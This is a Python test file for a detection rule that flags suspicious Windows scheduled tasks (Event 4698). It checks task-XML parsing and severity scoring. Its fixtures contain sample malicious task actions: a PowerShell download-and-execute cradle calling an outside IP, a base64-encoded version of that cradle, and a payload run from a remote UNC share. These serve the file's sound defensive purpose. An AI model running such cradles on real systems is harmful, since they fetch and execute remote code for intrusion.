"""Scheduled-task action analysis (Event 4698).

The task NAME is attacker-chosen and carries no signal: every fixture below is
called ``\\Microsoft\\Windows\\SysUpdate``, which looks entirely legitimate. The
rule must judge on the task's ACTION -- the binary it runs, its arguments, the
account, and whether it is hidden.

Each detection gets the required set: true positive, benign negative, boundary,
and missing-field.
"""

from __future__ import annotations

import pytest

from config import DetectionConfig
from detections import run_detections
from parsers import parse_task_content

CFG = DetectionConfig()
DECEPTIVE_NAME = "\\Microsoft\\Windows\\SysUpdate"


def task_xml(command, arguments="", user="S-1-5-18", hidden="false",
             run_level="LeastPrivilege", working_dir=""):
    """Real-shaped, namespaced Windows task definition."""
    return (
        '<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">'
        "<RegistrationInfo><Author>CORP\\admin</Author></RegistrationInfo>"
        "<Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>"
        f'<Principals><Principal id="Author"><UserId>{user}</UserId>'
        f"<RunLevel>{run_level}</RunLevel></Principal></Principals>"
        f"<Settings><Hidden>{hidden}</Hidden><Enabled>true</Enabled></Settings>"
        f"<Actions><Exec><Command>{command}</Command><Arguments>{arguments}</Arguments>"
        f"<WorkingDirectory>{working_dir}</WorkingDirectory></Exec></Actions></Task>"
    )


def detect(make_event, content=None, name=DECEPTIVE_NAME):
    raw = {"TaskName": name}
    if content is not None:
        raw["TaskContent"] = content
    e = make_event(4698, task_name=name, raw=raw)
    return next(d for d in run_detections([e], CFG)[0] if d.detection_id == "EVTX-4698")


# =========================================================================
# Parsing
# =========================================================================

def test_task_content_fields_are_extracted():
    info = parse_task_content(task_xml(
        "C:\\Windows\\Temp\\p.exe", "-nop -enc AAAA",
        hidden="true", run_level="HighestAvailable", working_dir="C:\\Windows\\Temp"))
    assert info["command"] == "C:\\Windows\\Temp\\p.exe"
    assert info["arguments"] == "-nop -enc AAAA"
    assert info["hidden"] is True
    assert info["run_level"] == "HighestAvailable"
    assert info["user_id"] == "S-1-5-18"
    assert "LogonTrigger" in info["triggers"]
    assert info["full_command"].startswith("C:\\Windows\\Temp\\p.exe")


def test_namespaced_task_xml_is_handled():
    """Real Windows task XML always carries the MIT task namespace."""
    assert parse_task_content(task_xml("C:\\Windows\\System32\\defrag.exe"))["command"]


@pytest.mark.parametrize("bad", ["<Task><broken", "", "-", "N/A", None, "not xml at all", "{}"])
def test_malformed_task_content_never_raises(bad):
    assert parse_task_content(bad) == {}


# =========================================================================
# True positives -- the action is what betrays the task
# =========================================================================

def test_encoded_powershell_from_temp_is_high(make_event):
    d = detect(make_event, task_xml("C:\\Windows\\Temp\\p.exe", "-nop -w hidden -enc SQBFAFgA",
                                    hidden="true", run_level="HighestAvailable"))
    assert d.severity == "high"
    assert "suspicious location" in d.evidence or "encoded" in d.evidence.lower()


def test_download_cradle_in_task_action_is_high(make_event):
    d = detect(make_event, task_xml(
        "powershell.exe", "-c IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a')"))
    assert d.severity == "high"


def test_task_running_from_remote_unc_path_is_high(make_event):
    d = detect(make_event, task_xml("\\\\198.51.100.9\\share\\payload.exe"))
    assert d.severity == "high"
    assert "UNC" in d.evidence


def test_base64_payload_in_task_is_decoded_into_evidence(make_event):
    import base64
    blob = base64.b64encode(
        "IEX (New-Object Net.WebClient).DownloadString('http://x')".encode("utf-16-le")).decode()
    d = detect(make_event, task_xml("powershell.exe", f"-nop -w hidden -enc {blob}"))
    assert d.severity == "high"
    assert "DECODED" in d.evidence


# =========================================================================
# Benign negatives -- routine administration must not be escalated
# =========================================================================

@pytest.mark.parametrize("command,arguments", [
    ("C:\\Program Files\\Vendor\\updater.exe", "/silent"),
    ("C:\\Windows\\System32\\defrag.exe", "-c -h -o"),
    ("C:\\Program Files\\Backup\\agent.exe", "--nightly"),
    ("C:\\Windows\\System32\\cleanmgr.exe", "/sagerun:1"),
])
def test_legitimate_tasks_are_not_high(make_event, command, arguments):
    d = detect(make_event, task_xml(command, arguments))
    assert d.severity != "high", f"benign task escalated: {command}"


def test_system_context_alone_is_not_high(make_event):
    """Most legitimate maintenance tasks run as SYSTEM; that alone proves nothing."""
    d = detect(make_event, task_xml("C:\\Windows\\System32\\defrag.exe", user="S-1-5-18"))
    assert d.severity != "high"


# =========================================================================
# Boundary -- weak signals only combine into high when several coincide
# =========================================================================

def test_single_weak_attribute_is_medium(make_event):
    d = detect(make_event, task_xml("C:\\Program Files\\App\\a.exe", hidden="true"))
    assert d.severity == "medium"


def test_multiple_weak_attributes_combine_to_high_with_low_confidence(make_event):
    d = detect(make_event, task_xml("C:\\Program Files\\App\\a.exe", hidden="true",
                                    run_level="HighestAvailable", user="S-1-5-18"))
    assert d.severity == "high"
    assert d.confidence == "low", "combined weak signals must not claim high confidence"


# =========================================================================
# Missing fields -- absence of evidence must be stated, not assumed benign
# =========================================================================

def test_missing_task_content_says_action_was_not_inspected(make_event):
    d = detect(make_event, content=None)
    assert d.severity == "medium"
    assert "could NOT be inspected" in d.confidence_reason
    assert "unparseable" in d.evidence or "absent" in d.evidence


def test_task_with_no_exec_action_is_handled(make_event):
    xml = ('<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">'
           "<Actions><ComHandler><ClassId>{guid}</ClassId></ComHandler></Actions></Task>")
    d = detect(make_event, xml)
    assert d.detection_id == "EVTX-4698"


def test_different_hosts_produce_separate_findings(make_event):
    a = make_event(4698, task_name="T", host="H1", raw={"TaskName": "T"})
    b = make_event(4698, task_name="T", host="H2", raw={"TaskName": "T"})
    found = [d for d in run_detections([a, b], CFG)[0] if d.detection_id == "EVTX-4698"]
    assert len(found) == 2
    assert {d.host for d in found} == {"H1", "H2"}
